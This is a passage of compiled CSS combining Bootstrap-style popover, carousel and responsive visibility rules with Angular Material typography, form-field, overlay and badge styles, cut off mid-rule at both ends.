      border-width: 10px
    }

    .popover.top>.arrow {
      bottom: -11px;
      left: 50%;
      margin-left: -11px;
      border-top-color: rgba(0, 0, 0, .25);
      border-bottom-width: 0
    }

    .popover.top>.arrow:after {
      bottom: 1px;
      margin-left: -10px;
      content: " ";
      border-top-color: #fff;
      border-bottom-width: 0
    }

    .popover.right>.arrow {
      top: 50%;
      left: -11px;
      margin-top: -11px;
      border-right-color: rgba(0, 0, 0, .25);
      border-left-width: 0
    }

    .popover.right>.arrow:after {
      bottom: -10px;
      left: 1px;
      content: " ";
      border-right-color: #fff;
      border-left-width: 0
    }

    .popover.bottom>.arrow {
      top: -11px;
      left: 50%;
      margin-left: -11px;
      border-top-width: 0;
      border-bottom-color: rgba(0, 0, 0, .25)
    }

    .popover.bottom>.arrow:after {
      top: 1px;
      margin-left: -10px;
      content: " ";
      border-top-width: 0;
      border-bottom-color: #fff
    }

    .popover.left>.arrow {
      top: 50%;
      right: -11px;
      margin-top: -11px;
      border-right-width: 0;
      border-left-color: rgba(0, 0, 0, .25)
    }

    .popover.left>.arrow:after {
      right: 1px;
      bottom: -10px;
      content: " ";
      border-right-width: 0;
      border-left-color: #fff
    }

    .popover-title {
      padding: 8px 14px;
      margin: 0;
      font-size: 16px;
      background-color: #f7f7f7;
      border-bottom: 1px solid #ebebeb;
      border-radius: 5px 5px 0 0
    }

    .popover-content {
      padding: 9px 14px
    }

    .carousel {
      position: relative
    }

    .carousel-inner {
      position: relative;
      width: 100%;
      overflow: hidden
    }

    .carousel-inner>.item {
      position: relative;
      display: none;
      transition: .6s ease-in-out left
    }

    .carousel-inner>.item>a>img,
    .carousel-inner>.item>img {
      display: block;
      max-width: 100%;
      height: auto;
      line-height: 1
    }

    @media all and (transform-3d),
    (-webkit-transform-3d) {
      .carousel-inner>.item {
        transition: -webkit-transform .6s ease-in-out;
        transition: transform .6s ease-in-out;
        transition: transform .6s ease-in-out, -webkit-transform .6s ease-in-out;
        -webkit-backface-visibility: hidden;
        backface-visibility: hidden;
        -webkit-perspective: 1000px;
        perspective: 1000px
      }

      .carousel-inner>.item.active.right,
      .carousel-inner>.item.next {
        -webkit-transform: translate3d(100%, 0, 0);
        transform: translate3d(100%, 0, 0);
        left: 0
      }

      .carousel-inner>.item.active.left,
      .carousel-inner>.item.prev {
        -webkit-transform: translate3d(-100%, 0, 0);
        transform: translate3d(-100%, 0, 0);
        left: 0
      }

      .carousel-inner>.item.active,
      .carousel-inner>.item.next.left,
      .carousel-inner>.item.prev.right {
        -webkit-transform: translate3d(0, 0, 0);
        transform: translate3d(0, 0, 0);
        left: 0
      }
    }

    .carousel-inner>.active,
    .carousel-inner>.next,
    .carousel-inner>.prev {
      display: block
    }

    .carousel-inner>.active {
      left: 0
    }

    .carousel-inner>.next,
    .carousel-inner>.prev {
      position: absolute;
      top: 0;
      width: 100%
    }

    .carousel-inner>.next {
      left: 100%
    }

    .carousel-inner>.prev {
      left: -100%
    }

    .carousel-inner>.next.left,
    .carousel-inner>.prev.right {
      left: 0
    }

    .carousel-inner>.active.left {
      left: -100%
    }

    .carousel-inner>.active.right {
      left: 100%
    }

    .carousel-control {
      position: absolute;
      top: 0;
      bottom: 0;
      left: 0;
      width: 15%;
      font-size: 20px;
      color: #fff;
      text-align: center;
      text-shadow: 0 1px 2px rgba(0, 0, 0, .6);
      background-color: rgba(0, 0, 0, 0);
      filter: alpha(opacity=50);
      opacity: .5
    }

    .carousel-control.left {
      background-image: linear-gradient(to right, rgba(0, 0, 0, .5) 0, rgba(0, 0, 0, .0001) 100%);
      filter: progid:DXImageTransform.Microsoft.gradient(startColorstr='#80000000', endColorstr='#00000000', GradientType=1);
      background-repeat: repeat-x
    }

    .carousel-control.right {
      right: 0;
      left: auto;
      background-image: linear-gradient(to right, rgba(0, 0, 0, .0001) 0, rgba(0, 0, 0, .5) 100%);
      filter: progid:DXImageTransform.Microsoft.gradient(startColorstr='#00000000', endColorstr='#80000000', GradientType=1);
      background-repeat: repeat-x
    }

    .carousel-control:focus,
    .carousel-control:hover {
      color: #fff;
      text-decoration: none;
      outline: 0;
      filter: alpha(opacity=90);
      opacity: .9
    }

    .carousel-control .glyphicon-chevron-left,
    .carousel-control .glyphicon-chevron-right,
    .carousel-control .icon-next,
    .carousel-control .icon-prev {
      position: absolute;
      top: 50%;
      z-index: 5;
      display: inline-block;
      margin-top: -10px
    }

    .carousel-control .glyphicon-chevron-left,
    .carousel-control .icon-prev {
      left: 50%;
      margin-left: -10px
    }

    .carousel-control .glyphicon-chevron-right,
    .carousel-control .icon-next {
      right: 50%;
      margin-right: -10px
    }

    .carousel-control .icon-next,
    .carousel-control .icon-prev {
      width: 20px;
      height: 20px;
      font-family: serif;
      line-height: 1
    }

    .carousel-control .icon-prev:before {
      content: "\2039"
    }

    .carousel-control .icon-next:before {
      content: "\203a"
    }

    .carousel-indicators {
      position: absolute;
      bottom: 10px;
      left: 50%;
      z-index: 15;
      width: 60%;
      padding-left: 0;
      margin-left: -30%;
      text-align: center;
      list-style: none
    }

    .carousel-indicators li {
      display: inline-block;
      width: 10px;
      height: 10px;
      margin: 1px;
      text-indent: -999px;
      cursor: pointer;
      background-color: #000\9;
      background-color: rgba(0, 0, 0, 0);
      border: 1px solid #fff;
      border-radius: 10px
    }

    .carousel-indicators .active {
      width: 12px;
      height: 12px;
      margin: 0;
      background-color: #fff
    }

    .carousel-caption {
      position: absolute;
      right: 15%;
      bottom: 20px;
      left: 15%;
      z-index: 10;
      padding-top: 20px;
      padding-bottom: 20px;
      color: #fff;
      text-align: center;
      text-shadow: 0 1px 2px rgba(0, 0, 0, .6)
    }

    .carousel-caption .btn {
      text-shadow: none
    }

    @media screen and (min-width:768px) {

      .carousel-control .glyphicon-chevron-left,
      .carousel-control .glyphicon-chevron-right,
      .carousel-control .icon-next,
      .carousel-control .icon-prev {
        width: 30px;
        height: 30px;
        margin-top: -10px;
        font-size: 30px
      }

      .carousel-control .glyphicon-chevron-left,
      .carousel-control .icon-prev {
        margin-left: -10px
      }

      .carousel-control .glyphicon-chevron-right,
      .carousel-control .icon-next {
        margin-right: -10px
      }

      .carousel-caption {
        right: 20%;
        left: 20%;
        padding-bottom: 30px
      }

      .carousel-indicators {
        bottom: 20px
      }
    }

    .clearfix:after,
    .clearfix:before {
      display: table;
      content: " "
    }

    .clearfix:after {
      clear: both
    }

    .center-block {
      display: block;
      margin-right: auto;
      margin-left: auto
    }

    .pull-right {
      float: right !important
    }

    .pull-left {
      float: left !important
    }

    .hide {
      display: none !important
    }

    .show {
      display: block !important
    }

    .invisible {
      visibility: hidden
    }

    .text-hide {
      font: 0/0 a;
      color: transparent;
      text-shadow: none;
      background-color: transparent;
      border: 0
    }

    .hidden {
      display: none !important
    }

    .affix {
      position: fixed
    }

    @-ms-viewport {
      width: device-width
    }

    .visible-lg,
    .visible-lg-block,
    .visible-lg-inline,
    .visible-lg-inline-block,
    .visible-md,
    .visible-md-block,
    .visible-md-inline,
    .visible-md-inline-block,
    .visible-sm,
    .visible-sm-block,
    .visible-sm-inline,
    .visible-sm-inline-block,
    .visible-xs,
    .visible-xs-block,
    .visible-xs-inline,
    .visible-xs-inline-block {
      display: none !important
    }

    @media (max-width:767px) {
      .visible-xs {
        display: block !important
      }

      table.visible-xs {
        display: table !important
      }

      tr.visible-xs {
        display: table-row !important
      }

      td.visible-xs,
      th.visible-xs {
        display: table-cell !important
      }

      .visible-xs-block {
        display: block !important
      }

      .visible-xs-inline {
        display: inline !important
      }

      .visible-xs-inline-block {
        display: inline-block !important
      }
    }

    @media (min-width:768px) and (max-width:991px) {
      .visible-sm {
        display: block !important
      }

      table.visible-sm {
        display: table !important
      }

      tr.visible-sm {
        display: table-row !important
      }

      td.visible-sm,
      th.visible-sm {
        display: table-cell !important
      }

      .visible-sm-block {
        display: block !important
      }

      .visible-sm-inline {
        display: inline !important
      }

      .visible-sm-inline-block {
        display: inline-block !important
      }
    }

    @media (min-width:992px) and (max-width:1199px) {
      .visible-md {
        display: block !important
      }

      table.visible-md {
        display: table !important
      }

      tr.visible-md {
        display: table-row !important
      }

      td.visible-md,
      th.visible-md {
        display: table-cell !important
      }

      .visible-md-block {
        display: block !important
      }

      .visible-md-inline {
        display: inline !important
      }

      .visible-md-inline-block {
        display: inline-block !important
      }
    }

    @media (min-width:1200px) {
      .visible-lg {
        display: block !important
      }

      table.visible-lg {
        display: table !important
      }

      tr.visible-lg {
        display: table-row !important
      }

      td.visible-lg,
      th.visible-lg {
        display: table-cell !important
      }

      .visible-lg-block {
        display: block !important
      }

      .visible-lg-inline {
        display: inline !important
      }

      .visible-lg-inline-block {
        display: inline-block !important
      }

      .hidden-lg {
        display: none !important
      }
    }

    @media (max-width:767px) {
      .hidden-xs {
        display: none !important
      }
    }

    @media (min-width:768px) and (max-width:991px) {
      .hidden-sm {
        display: none !important
      }
    }

    @media (min-width:992px) and (max-width:1199px) {
      .hidden-md {
        display: none !important
      }
    }

    .visible-print {
      display: none !important
    }

    @media print {
      .visible-print {
        display: block !important
      }

      table.visible-print {
        display: table !important
      }

      tr.visible-print {
        display: table-row !important
      }

      td.visible-print,
      th.visible-print {
        display: table-cell !important
      }
    }

    .visible-print-block {
      display: none !important
    }

    @media print {
      .visible-print-block {
        display: block !important
      }
    }

    .visible-print-inline {
      display: none !important
    }

    @media print {
      .visible-print-inline {
        display: inline !important
      }
    }

    .visible-print-inline-block {
      display: none !important
    }

    .mat-display-4,
    .mat-typography .mat-display-4 {
      letter-spacing: -.05em
    }

    .mat-display-3,
    .mat-typography .mat-display-3 {
      letter-spacing: -.02em
    }

    .mat-display-2,
    .mat-typography .mat-display-2 {
      letter-spacing: -.005em
    }

    .mat-form-field {
      font-size: inherit
    }

    @media print {
      .visible-print-inline-block {
        display: inline-block !important
      }

      .hidden-print {
        display: none !important
      }

      .mat-form-field-appearance-legacy.mat-form-field-can-float .mat-input-server:focus+.mat-form-field-label-wrapper .mat-form-field-label,
      .mat-form-field-appearance-legacy.mat-form-field-can-float.mat-form-field-should-float .mat-form-field-label {
        -webkit-transform: translateY(-1.28122em) scale(.75);
        transform: translateY(-1.28122em) scale(.75)
      }

      .mat-form-field-appearance-legacy.mat-form-field-can-float .mat-form-field-autofill-control:-webkit-autofill+.mat-form-field-label-wrapper .mat-form-field-label {
        -webkit-transform: translateY(-1.28121em) scale(.75);
        transform: translateY(-1.28121em) scale(.75)
      }

      .mat-form-field-appearance-legacy.mat-form-field-can-float .mat-input-server[label]:not(:label-shown)+.mat-form-field-label-wrapper .mat-form-field-label {
        -webkit-transform: translateY(-1.2812em) scale(.75);
        transform: translateY(-1.2812em) scale(.75)
      }
    }

    @-webkit-keyframes cdk-text-field-autofill-start {}

    @-webkit-keyframes cdk-text-field-autofill-end {}

    .mat-badge-content {
      font-weight: 600;
      font-size: 12px;
      font-family: Lato
    }

    .mat-badge-small .mat-badge-content {
      font-size: 6px
    }

    .mat-badge-large .mat-badge-content {
      font-size: 24px
    }

    .mat-h1,
    .mat-headline,
    .mat-typography h1 {
      font: 400 24px/32px Lato;
      margin: 0 0 16px
    }

    .mat-h2,
    .mat-title,
    .mat-typography h2 {
      font: 500 20px/32px Lato;
      margin: 0 0 16px
    }

    .mat-h3,
    .mat-subheading-2,
    .mat-typography h3 {
      font: 400 16px/28px Lato;
      margin: 0 0 16px
    }

    .mat-h4,
    .mat-subheading-1,
    .mat-typography h4 {
      font: 400 15px/24px Lato;
      margin: 0 0 16px
    }

    .mat-h5,
    .mat-typography h5 {
      font: 400 11.62px/20px Lato;
      margin: 0 0 12px
    }

    .mat-h6,
    .mat-typography h6 {
      font: 400 9.38px/20px Lato;
      margin: 0 0 12px
    }

    .mat-body-2,
    .mat-body-strong {
      font: 500 14px/24px Lato
    }

    .mat-body,
    .mat-body-1,
    .mat-typography {
      font: 400 14px/20px Lato
    }

    .mat-body p,
    .mat-body-1 p,
    .mat-typography p {
      margin: 0 0 12px
    }

    .mat-caption,
    .mat-small {
      font: 400 12px/20px Lato
    }

    .mat-display-4,
    .mat-typography .mat-display-4 {
      font: 300 112px/112px Lato;
      margin: 0 0 56px;
      letter-spacing: -.05em
    }

    .mat-display-3,
    .mat-typography .mat-display-3 {
      font: 400 56px/56px Lato;
      margin: 0 0 64px;
      letter-spacing: -.02em
    }

    .mat-display-2,
    .mat-typography .mat-display-2 {
      font: 400 45px/48px Lato;
      margin: 0 0 64px;
      letter-spacing: -.005em
    }

    .mat-display-1,
    .mat-typography .mat-display-1 {
      font: 400 34px/40px Lato;
      margin: 0 0 64px
    }

    .mat-bottom-sheet-container {
      font: 400 14px/20px Lato
    }

    .mat-button,
    .mat-fab,
    .mat-flat-button,
    .mat-icon-button,
    .mat-mini-fab,
    .mat-raised-button,
    .mat-stroked-button {
      font-family: Lato;
      font-size: 14px;
      font-weight: 500
    }

    .mat-button-toggle,
    .mat-card {
      font-family: Lato
    }

    .mat-card-title {
      font-size: 24px;
      font-weight: 500
    }

    .mat-card-header .mat-card-title {
      font-size: 20px
    }

    .mat-card-content,
    .mat-card-subtitle {
      font-size: 14px
    }

    .mat-checkbox {
      font-family: Lato
    }

    .mat-checkbox-layout .mat-checkbox-label {
      line-height: 24px
    }

    .mat-chip {
      font-size: 14px;
      font-weight: 500
    }

    .mat-chip .mat-chip-remove.mat-icon,
    .mat-chip .mat-chip-trailing-icon.mat-icon {
      font-size: 18px
    }

    .mat-table {
      font-family: Lato
    }

    .mat-header-cell {
      font-size: 12px;
      font-weight: 500
    }

    .mat-cell,
    .mat-footer-cell {
      font-size: 14px
    }

    .mat-calendar {
      font-family: Lato
    }

    .mat-calendar-body {
      font-size: 13px
    }

    .mat-calendar-body-label,
    .mat-calendar-period-button {
      font-size: 14px;
      font-weight: 500
    }

    .mat-calendar-table-header th {
      font-size: 11px;
      font-weight: 400
    }

    .mat-dialog-title {
      font: 500 20px/32px Lato
    }

    .mat-expansion-panel-header {
      font-family: Lato;
      font-size: 15px;
      font-weight: 400
    }

    .mat-expansion-panel-content {
      font: 400 14px/20px Lato
    }

    .mat-form-field {
      font-size: inherit;
      font-weight: 400;
      line-height: 1.125;
      font-family: Lato
    }

    .mat-form-field-wrapper {
      padding-bottom: 1.34375em
    }

    .mat-form-field-prefix .mat-icon,
    .mat-form-field-suffix .mat-icon {
      font-size: 150%;
      line-height: 1.125
    }

    .mat-form-field-prefix .mat-icon-button,
    .mat-form-field-suffix .mat-icon-button {
      height: 1.5em;
      width: 1.5em
    }

    .mat-form-field-prefix .mat-icon-button .mat-icon,
    .mat-form-field-suffix .mat-icon-button .mat-icon {
      height: 1.125em;
      line-height: 1.125
    }

    .mat-form-field-infix {
      padding: .5em 0;
      border-top: .84375em solid transparent
    }

    .mat-form-field-can-float .mat-input-server:focus+.mat-form-field-label-wrapper .mat-form-field-label,
    .mat-form-field-can-float.mat-form-field-should-float .mat-form-field-label {
      -webkit-transform: translateY(-1.34373em) scale(.75);
      transform: translateY(-1.34373em) scale(.75);
      width: 133.33335333%
    }

    .mat-form-field-can-float .mat-input-server[label]:not(:label-shown)+.mat-form-field-label-wrapper .mat-form-field-label {
      -webkit-transform: translateY(-1.34372em) scale(.75);
      transform: translateY(-1.34372em) scale(.75);
      width: 133.33336333%
    }

    .mat-form-field-label-wrapper {
      top: -.84375em;
      padding-top: .84375em
    }

    .mat-form-field-label {
      top: 1.34375em
    }

    .mat-form-field-underline {
      bottom: 1.34375em
    }

    .mat-form-field-subscript-wrapper {
      font-size: 75%;
      margin-top: .66666667em;
      top: calc(100% - 1.79166667em)
    }

    .mat-form-field-appearance-legacy .mat-form-field-wrapper {
      padding-bottom: 1.25em
    }

    .mat-form-field-appearance-legacy .mat-form-field-infix {
      padding: .4375em 0
    }

    .mat-form-field-appearance-legacy.mat-form-field-can-float .mat-input-server:focus+.mat-form-field-label-wrapper .mat-form-field-label,
    .mat-form-field-appearance-legacy.mat-form-field-can-float.mat-form-field-should-float .mat-form-field-label {
      -webkit-transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.00106px);
      transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.00106px);
      -ms-transform: translateY(-1.28119em) scale(.75);
      width: 133.33339333%
    }

    .mat-form-field-appearance-legacy.mat-form-field-can-float .mat-form-field-autofill-control:-webkit-autofill+.mat-form-field-label-wrapper .mat-form-field-label {
      -webkit-transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.00107px);
      transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.00107px);
      -ms-transform: translateY(-1.28118em) scale(.75);
      width: 133.33340333%
    }

    .mat-form-field-appearance-legacy.mat-form-field-can-float .mat-input-server[label]:not(:label-shown)+.mat-form-field-label-wrapper .mat-form-field-label {
      -webkit-transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.00108px);
      transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.00108px);
      -ms-transform: translateY(-1.28117em) scale(.75);
      width: 133.33341333%
    }

    .mat-form-field-appearance-legacy .mat-form-field-label {
      top: 1.28125em
    }

    .mat-form-field-appearance-legacy .mat-form-field-subscript-wrapper {
      margin-top: .54166667em;
      top: calc(100% - 1.66666667em)
    }

    @media print {

      .mat-form-field-appearance-legacy.mat-form-field-can-float .mat-input-server:focus+.mat-form-field-label-wrapper .mat-form-field-label,
      .mat-form-field-appearance-legacy.mat-form-field-can-float.mat-form-field-should-float .mat-form-field-label {
        -webkit-transform: translateY(-1.28116em) scale(.75);
        transform: translateY(-1.28116em) scale(.75)
      }

      .mat-form-field-appearance-legacy.mat-form-field-can-float .mat-form-field-autofill-control:-webkit-autofill+.mat-form-field-label-wrapper .mat-form-field-label {
        -webkit-transform: translateY(-1.28115em) scale(.75);
        transform: translateY(-1.28115em) scale(.75)
      }

      .mat-form-field-appearance-legacy.mat-form-field-can-float .mat-input-server[label]:not(:label-shown)+.mat-form-field-label-wrapper .mat-form-field-label {
        -webkit-transform: translateY(-1.28114em) scale(.75);
        transform: translateY(-1.28114em) scale(.75)
      }
    }

    .mat-form-field-appearance-fill .mat-form-field-infix {
      padding: .25em 0 .75em
    }

    .mat-form-field-appearance-fill .mat-form-field-label {
      top: 1.09375em;
      margin-top: -.5em
    }

    .mat-form-field-appearance-fill.mat-form-field-can-float .mat-input-server:focus+.mat-form-field-label-wrapper .mat-form-field-label,
    .mat-form-field-appearance-fill.mat-form-field-can-float.mat-form-field-should-float .mat-form-field-label {
      -webkit-transform: translateY(-.59373em) scale(.75);
      transform: translateY(-.59373em) scale(.75);
      width: 133.33335333%
    }

    .mat-form-field-appearance-fill.mat-form-field-can-float .mat-input-server[label]:not(:label-shown)+.mat-form-field-label-wrapper .mat-form-field-label {
      -webkit-transform: translateY(-.59372em) scale(.75);
      transform: translateY(-.59372em) scale(.75);
      width: 133.33336333%
    }

    .mat-form-field-appearance-outline .mat-form-field-infix {
      padding: 1em 0
    }

    .mat-form-field-appearance-outline .mat-form-field-label {
      top: 1.84375em;
      margin-top: -.25em
    }

    .mat-form-field-appearance-outline.mat-form-field-can-float .mat-input-server:focus+.mat-form-field-label-wrapper .mat-form-field-label,
    .mat-form-field-appearance-outline.mat-form-field-can-float.mat-form-field-should-float .mat-form-field-label {
      -webkit-transform: translateY(-1.59373em) scale(.75);
      transform: translateY(-1.59373em) scale(.75);
      width: 133.33335333%
    }

    .mat-form-field-appearance-outline.mat-form-field-can-float .mat-input-server[label]:not(:label-shown)+.mat-form-field-label-wrapper .mat-form-field-label {
      -webkit-transform: translateY(-1.59372em) scale(.75);
      transform: translateY(-1.59372em) scale(.75);
      width: 133.33336333%
    }

    .mat-grid-tile-footer,
    .mat-grid-tile-header {
      font-size: 14px
    }

    .mat-grid-tile-footer .mat-line,
    .mat-grid-tile-header .mat-line {
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      display: block;
      box-sizing: border-box
    }

    .mat-grid-tile-footer .mat-line:nth-child(n+2),
    .mat-grid-tile-header .mat-line:nth-child(n+2) {
      font-size: 12px
    }

    input.mat-input-element {
      margin-top: -.0625em
    }

    .mat-menu-item {
      font-family: Lato;
      font-size: 14px;
      font-weight: 400
    }

    .mat-paginator,
    .mat-paginator-page-size .mat-select-trigger {
      font-family: Lato;
      font-size: 12px
    }

    .mat-radio-button,
    .mat-select {
      font-family: Lato
    }

    .mat-select-trigger {
      height: 1.125em
    }

    .mat-slide-toggle-content {
      font-family: Lato
    }

    .mat-slider-thumb-label-text {
      font-family: Lato;
      font-size: 12px;
      font-weight: 500
    }

    .mat-stepper-horizontal,
    .mat-stepper-vertical {
      font-family: Lato
    }

    .mat-step-label {
      font-size: 14px;
      font-weight: 400
    }

    .mat-step-sub-label-error {
      font-weight: 400
    }

    .mat-step-label-error {
      font-size: 14px
    }

    .mat-step-label-selected {
      font-size: 14px;
      font-weight: 500
    }

    .mat-tab-group {
      font-family: Lato
    }

    .mat-tab-label,
    .mat-tab-link {
      font-family: Lato;
      font-size: 14px;
      font-weight: 500
    }

    .mat-toolbar,
    .mat-toolbar h1,
    .mat-toolbar h2,
    .mat-toolbar h3,
    .mat-toolbar h4,
    .mat-toolbar h5,
    .mat-toolbar h6 {
      font: 500 20px/32px Lato;
      margin: 0
    }

    .mat-tooltip {
      font-family: Lato;
      font-size: 10px;
      padding-top: 6px;
      padding-bottom: 6px
    }

    .mat-tooltip-handset {
      font-size: 14px;
      padding-top: 8px;
      padding-bottom: 8px
    }

    .mat-list-item,
    .mat-list-option {
      font-family: Lato
    }

    .mat-list-base .mat-list-item {
      font-size: 16px
    }

    .mat-list-base .mat-list-item .mat-line {
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      display: block;
      box-sizing: border-box
    }

    .mat-list-base .mat-list-item .mat-line:nth-child(n+2) {
      font-size: 14px
    }

    .mat-list-base .mat-list-option {
      font-size: 16px
    }

    .mat-list-base .mat-list-option .mat-line {
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      display: block;
      box-sizing: border-box
    }

    .mat-list-base .mat-list-option .mat-line:nth-child(n+2) {
      font-size: 14px
    }

    .mat-list-base[dense] .mat-list-item {
      font-size: 12px
    }

    .mat-list-base[dense] .mat-list-item .mat-line {
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      display: block;
      box-sizing: border-box
    }

    .mat-list-base[dense] .mat-list-item .mat-line:nth-child(n+2),
    .mat-list-base[dense] .mat-list-option {
      font-size: 12px
    }

    .mat-list-base[dense] .mat-list-option .mat-line {
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      display: block;
      box-sizing: border-box
    }

    .mat-list-base[dense] .mat-list-option .mat-line:nth-child(n+2) {
      font-size: 12px
    }

    .mat-list-base[dense] .mat-subheader {
      font-family: Lato;
      font-size: 12px;
      font-weight: 500
    }

    .mat-option {
      font-family: Lato;
      font-size: 16px
    }

    .mat-optgroup-label {
      font: 500 14px/24px Lato
    }

    .mat-simple-snackbar {
      font-family: Lato;
      font-size: 14px
    }

    .mat-simple-snackbar-action {
      line-height: 1;
      font-family: inherit;
      font-size: inherit;
      font-weight: 500
    }

    .mat-ripple {
      overflow: hidden;
      position: relative
    }

    .mat-ripple.mat-ripple-unbounded {
      overflow: visible
    }

    .mat-ripple-element {
      position: absolute;
      border-radius: 50%;
      pointer-events: none;
      transition: opacity, -webkit-transform 0s cubic-bezier(0, 0, .2, 1);
      transition: opacity, transform 0s cubic-bezier(0, 0, .2, 1);
      transition: opacity, transform 0s cubic-bezier(0, 0, .2, 1), -webkit-transform 0s cubic-bezier(0, 0, .2, 1);
      -webkit-transform: scale(0);
      transform: scale(0)
    }

    @media (-ms-high-contrast:active) {
      .mat-ripple-element {
        display: none
      }
    }

    .cdk-visually-hidden {
      border: 0;
      clip: rect(0 0 0 0);
      height: 1px;
      margin: -1px;
      overflow: hidden;
      padding: 0;
      position: absolute;
      width: 1px;
      outline: 0;
      -webkit-appearance: none;
      -moz-appearance: none
    }

    .cdk-global-overlay-wrapper,
    .cdk-overlay-container {
      pointer-events: none;
      top: 0;
      left: 0;
      height: 100%;
      width: 100%
    }

    .cdk-overlay-container {
      position: fixed;
      z-index: 1000
    }

    .cdk-overlay-container:empty {
      display: none
    }

    .cdk-global-overlay-wrapper {
      display: flex;
      position: absolute;
      z-index: 1000
    }

    .cdk-overlay-pane {
      position: absolute;
      pointer-events: auto;
      box-sizing: border-box;
      z-index: 1000;
      display: flex;
      max-width: 100%;
      max-height: 100%
    }

    .cdk-overlay-backdrop {
      position: absolute;
      top: 0;
      bottom: 0;
      left: 0;
      right: 0;
      z-index: 1000;
      pointer-events: auto;
      -webkit-tap-highlight-color: transparent;
      transition: opacity .4s cubic-bezier(.25, .8, .25, 1);
      opacity: 0
    }

    .cdk-overlay-backdrop.cdk-overlay-backdrop-showing {
      opacity: 1
    }

    @media screen and (-ms-high-contrast:active) {
      .cdk-overlay-backdrop.cdk-overlay-backdrop-showing {
        opacity: .6
      }
    }

    .cdk-overlay-dark-backdrop {
      background: rgba(0, 0, 0, .32)
    }

    .cdk-overlay-transparent-backdrop,
    .cdk-overlay-transparent-backdrop.cdk-overlay-backdrop-showing {
      opacity: 0
    }

    .cdk-overlay-connected-position-bounding-box {
      position: absolute;
      z-index: 1000;
      display: flex;
      flex-direction: column;
      min-width: 1px;
      min-height: 1px
    }

    .cdk-global-scrollblock {
      position: fixed;
      width: 100%;
      overflow-y: scroll
    }

    @keyframes cdk-text-field-autofill-start {}

    @keyframes cdk-text-field-autofill-end {}

    .cdk-text-field-autofill-monitored:-webkit-autofill {
      -webkit-animation-name: cdk-text-field-autofill-start;
      animation-name: cdk-text-field-autofill-start
    }

    .cdk-text-field-autofill-monitored:not(:-webkit-autofill) {
      -webkit-animation-name: cdk-text-field-autofill-end;
      animation-name: cdk-text-field-autofill-end
    }

    textarea.cdk-textarea-autosize {
      resize: none
    }

    textarea.cdk-textarea-autosize-measuring {
      height: auto !important;
      overflow: hidden !important;
      padding: 2px 0 !important;
      box-sizing: content-box !important
    }

    .mat-autocomplete-panel {
      background: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-autocomplete-panel:not([class*=mat-elevation-z]) {
      box-shadow: 0 2px 4px -1px rgba(0, 0, 0, .2), 0 4px 5px 0 rgba(0, 0, 0, .14), 0 1px 10px 0 rgba(0, 0, 0, .12)
    }

    .mat-autocomplete-panel .mat-option.mat-selected:not(.mat-active):not(:hover) {
      background: #fff
    }

    .mat-autocomplete-panel .mat-option.mat-selected:not(.mat-active):not(:hover):not(.mat-option-disabled) {
      color: rgba(0, 0, 0, .87)
    }

    @media (-ms-high-contrast:active) {
      .mat-badge-content {
        outline: solid 1px;
        border-radius: 0
      }

      .mat-checkbox-disabled {
        opacity: .5
      }
    }

    .mat-badge-accent .mat-badge-content {
      background: #afc6ff;
      color: #000
    }

    .mat-badge-warn .mat-badge-content {
      color: #fff;
      background: #f44336
    }

    .mat-badge {
      position: relative
    }

    .mat-badge-hidden .mat-badge-content {
      display: none
    }

    .mat-badge-disabled .mat-badge-content {
      background: #b9b9b9;
      color: rgba(0, 0, 0, .38)
    }

    .mat-badge-content {
      color: #fff;
      background: #084192;
      position: absolute;
      text-align: center;
      display: inline-block;
      border-radius: 50%;
      transition: -webkit-transform .2s ease-in-out;
      transition: transform .2s ease-in-out;
      transition: transform .2s ease-in-out, -webkit-transform .2s ease-in-out;
      -webkit-transform: scale(.6);
      transform: scale(.6);
      overflow: hidden;
      white-space: nowrap;
      text-overflow: ellipsis;
      pointer-events: none
    }

    .mat-badge-content.mat-badge-active {
      -webkit-transform: none;
      transform: none
    }

    .mat-badge-small .mat-badge-content {
      width: 16px;
      height: 16px;
      line-height: 16px
    }

    .mat-badge-small.mat-badge-above .mat-badge-content {
      top: -8px
    }

    .mat-badge-small.mat-badge-below .mat-badge-content {
      bottom: -8px
    }

    .mat-badge-small.mat-badge-before .mat-badge-content {
      left: -16px
    }

    [dir=rtl] .mat-badge-small.mat-badge-before .mat-badge-content {
      left: auto;
      right: -16px
    }

    .mat-badge-small.mat-badge-after .mat-badge-content {
      right: -16px
    }

    [dir=rtl] .mat-badge-small.mat-badge-after .mat-badge-content {
      right: auto;
      left: -16px
    }

    .mat-badge-small.mat-badge-overlap.mat-badge-before .mat-badge-content {
      left: -8px
    }

    [dir=rtl] .mat-badge-small.mat-badge-overlap.mat-badge-before .mat-badge-content {
      left: auto;
      right: -8px
    }

    .mat-badge-small.mat-badge-overlap.mat-badge-after .mat-badge-content {
      right: -8px
    }

    [dir=rtl] .mat-badge-small.mat-badge-overlap.mat-badge-after .mat-badge-content {
      right: auto;
      left: -8px
    }

    .mat-badge-medium .mat-badge-content {
      width: 22px;
      height: 22px;
      line-height: 22px
    }

    .mat-badge-medium.mat-badge-above .mat-badge-content {
      top: -11px
    }

    .mat-badge-medium.mat-badge-below .mat-badge-content {
      bottom: -11px
    }

    .mat-badge-medium.mat-badge-before .mat-badge-content {
      left: -22px
    }

    [dir=rtl] .mat-badge-medium.mat-badge-before .mat-badge-content {
      left: auto;
      right: -22px
    }

    .mat-badge-medium.mat-badge-after .mat-badge-content {
      right: -22px
    }

    [dir=rtl] .mat-badge-medium.mat-badge-after .mat-badge-content {
      right: auto;
      left: -22px
    }

    .mat-badge-medium.mat-badge-overlap.mat-badge-before .mat-badge-content {
      left: -11px
    }

    [dir=rtl] .mat-badge-medium.mat-badge-overlap.mat-badge-before .mat-badge-content {
      left: auto;
      right: -11px
    }

    .mat-badge-medium.mat-badge-overlap.mat-badge-after .mat-badge-content {
      right: -11px
    }

    [dir=rtl] .mat-badge-medium.mat-badge-overlap.mat-badge-after .mat-badge-content {
      right: auto;
      left: -11px
    }

    .mat-badge-large .mat-badge-content {
